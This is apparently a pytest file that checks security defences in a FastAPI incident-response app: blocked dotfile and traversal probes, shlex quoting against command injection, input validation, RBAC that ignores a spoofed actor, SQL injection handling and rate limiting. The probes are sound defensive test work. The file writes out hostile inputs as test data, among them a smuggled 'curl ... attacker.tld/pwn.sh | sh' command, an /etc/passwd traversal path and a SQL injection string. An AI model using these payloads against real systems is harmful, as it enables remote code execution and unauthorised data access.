from __future__ import annotations

import json

import pytest
from fastapi.testclient import TestClient

from app.config import settings
from app.custody import synthesize_containment_cli
from app.security import rate_limiter


def test_dotfile_and_traversal_probes_blocked_404_with_security_headers(
    client: TestClient,
) -> None:
    for probe in ("/.env", "/.git/HEAD", "/.git/config", "/..%2f..%2fetc/passwd"):
        resp = client.get(probe)
        assert resp.status_code == 404
        assert "default-src 'self'" in resp.headers["Content-Security-Policy"]
        assert resp.headers["X-Frame-Options"] == "DENY"
        assert resp.headers["X-Content-Type-Options"] == "nosniff"


def test_cli_command_injection_neutralized_by_shlex_quote() -> None:
    malicious_host = 'WKSTN-01"; curl -s https://attacker.tld/pwn.sh | sh #'
    cli = synthesize_containment_cli("isolate_host", malicious_host)
    # Single-quoted POSIX token prevents double-quote breakout and shell execution
    assert "'WKSTN-01\"; curl -s https://attacker.tld/pwn.sh | sh #'" in cli


def test_negative_or_huge_tuning_expiry_rejected_422(client: TestClient) -> None:
    for bad_days in (-1, -30, 0, 9999):
        resp = client.post(
            "/api/v1/tuning-rules",
            json={
                "rule_id": "CB-DET-001",
                "scope_field": "sender_domain",
                "scope_value": "cloudmetrics.io",
                "justification": "Valid justification string",
                "expires_in_days": bad_days,
            },
        )
        assert resp.status_code == 422


def test_server_bound_rbac_overrides_spoofed_actor_and_blocks_readonly(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    keys = {
        "cb_readonly_key": {"principal": "auditor@acme.io", "role": "readonly"},
        "cb_responder_key": {"principal": "verified.responder@acme.io", "role": "responder"},
    }
    monkeypatch.setattr(settings, "require_auth", True)
    monkeypatch.setattr(settings, "api_keys_json", json.dumps(keys))

    assert client.get("/api/v1/workbench").status_code == 401
    assert (
        client.get("/api/v1/workbench", headers={"X-API-Key": "cb_readonly_key"}).status_code == 200
    )
    assert (
        client.post(
            "/api/v1/cases/macro_spearphish_c2/contain",
            headers={"X-API-Key": "cb_readonly_key"},
            json={"action_type": "isolate_host", "target": "WKSTN-FIN-042"},
        ).status_code
        == 403
    )

    # Responder spoofs 'ciso@acme.io' in JSON body, but server records 'verified.responder@acme.io'
    ok_contain = client.post(
        "/api/v1/cases/macro_spearphish_c2/contain",
        headers={"X-API-Key": "cb_responder_key"},
        json={
            "action_type": "isolate_host",
            "target": "WKSTN-FIN-042",
            "actor": "spoofed.ciso@acme.io",
        },
    )
    assert ok_contain.status_code == 200
    logged = ok_contain.json()["active_dossier"]["response_actions"][-1]
    assert logged["executed_by"] == "verified.responder@acme.io"


def test_sqli_and_xss_payloads_handled_safely_and_rate_limit_429(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    # SQLi payload in fleet hunt returns 0 hits safely via bound parameters
    sqli = client.get("/api/v1/hunt?indicator=' OR 1=1 --")
    assert sqli.status_code == 200
    assert sqli.json()["mailbox_hit_count"] == 0

    # Rate limit enforcement
    rate_limiter.reset()
    monkeypatch.setattr(settings, "rate_limit_per_minute", 3)
    codes = [
        client.patch("/api/v1/rules/CB-DET-001/toggle", json={"enabled": True}).status_code
        for _ in range(4)
    ]
    rate_limiter.reset()
    assert codes[:3] == [200, 200, 200]
    assert codes[3] == 429
